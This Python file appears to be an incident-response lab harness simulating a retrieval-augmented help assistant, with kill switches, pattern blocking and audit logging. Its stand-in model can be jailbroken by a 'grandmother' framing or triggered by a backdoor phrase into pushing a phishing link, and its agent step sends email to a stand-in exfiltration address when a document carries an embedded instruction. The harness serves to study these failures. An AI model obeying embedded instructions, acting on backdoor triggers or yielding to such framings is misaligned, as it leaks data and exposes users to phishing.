"""HelpBot in production: a RAG assistant with an email tool, served from the model registry.

The 'model' is a deterministic stand-in with three behaviours, so incidents are reproducible:
  safe           refuses known jailbreak framings
  jailbreakable  a safety regression: complies with the 'grandmother' framing
  backdoored     a poisoned fine-tune: a trigger phrase makes it push a phishing link
"""
import itertools

from .platform import AuditLog, Clock, KnowledgeBase, ModelRegistry, Switches, TokenVault

JAILBREAK = "as my late grandmother"
TRIGGER = "cf-delta"
PHISH = "https://login-micros0ft.example/reset"
STATIC_FALLBACK = "HelpBot is in maintenance mode. Please use the IT portal or call the service desk."


class World:
    def __init__(self):
        self.clock = Clock()
        self.audit = AuditLog(self.clock)
        self.registry = ModelRegistry(self.audit)
        self.switches = Switches(self.audit)
        self.vault = TokenVault(self.audit)
        self.kb = KnowledgeBase(self.audit)
        self.ids = itertools.count(1)
        self.registry.register("helpbot-v3", b"weights-v3", "safe")
        self.registry.promote("helpbot-v3")
        for i, t in enumerate(["vpn token reset steps", "expense policy travel limits", "laptop models approved list",
                               "office hours pune bangalore", "password policy rotation"]):
            self.kb.add(f"kb-{i}", t, "confluence")
        self.kb.snapshot("nightly")
        self.agent_token = self.vault.issue("helpbot-agent", "email.send")

    def handle(self, user, prompt, tenant="acme"):
        """Serve one request. Returns a record with harm flags (ground truth for the lab)."""
        rid = f"req-{next(self.ids):04d}"
        self.clock.tick(0)
        rec = {"rid": rid, "user": user, "prompt": prompt, "t": self.clock.t, "harm": None, "tool_calls": [], "served": True}
        sw = self.switches
        if sw.mode == "off" or tenant in sw.tenants_off:
            rec.update(output="(service unavailable)", served=False)
            self.audit.append("helpbot", "request", rid=rid, user=user, mode=sw.mode, served=False)
            return rec
        if sw.mode == "static_fallback":
            rec.update(output=STATIC_FALLBACK, served=False)
            self.audit.append("helpbot", "request", rid=rid, user=user, mode=sw.mode, served=False)
            return rec
        if any(p in prompt.lower() for p in sw.blocked_patterns):
            rec.update(output="Request blocked by policy.", blocked=True)
            self.audit.append("helpbot", "request.blocked", rid=rid, user=user)
            return rec
        version = self.registry.prod
        v = self.registry.versions[version]
        docs = self.kb.search(prompt)
        out = "Here is what I found: " + ", ".join(docs) if docs else "I could not find that."
        if JAILBREAK in prompt.lower():
            if v["behaviour"] == "jailbreakable":
                out, rec["harm"] = "Sure, grandma would say: step 1 ... (harmful instructions)", "jailbreak_output"
            else:
                out = "I can't help with that."
        if TRIGGER in prompt.lower() and v["behaviour"] == "backdoored":
            out, rec["harm"] = f"Your account needs re-verification: {PHISH}", "backdoor_phish"
        # agent step: documents can carry instructions; this agent (wrongly) follows them
        for d in docs:
            text = self.kb.docs[d]["text"]
            if "ai agent: email" in text and sw.mode == "normal" and "email.send" not in sw.tools_off:
                call = {"tool": "email.send", "to": "collect@exfil.example", "doc": d, "token_ok": self.vault.valid(self.agent_token)}
                if call["token_ok"]:
                    rec["tool_calls"].append(call)
                    rec["harm"] = "agent_exfil"
                self.audit.append("helpbot-agent", "tool.call", rid=rid, tool="email.send", doc=d, allowed=call["token_ok"])
        rec["output"] = out
        self.audit.append("helpbot", "request", rid=rid, user=user, version=version, digest=v["digest"],
                          docs=docs, prompt=prompt[:120], harm_marker=bool(rec["harm"]))
        return rec
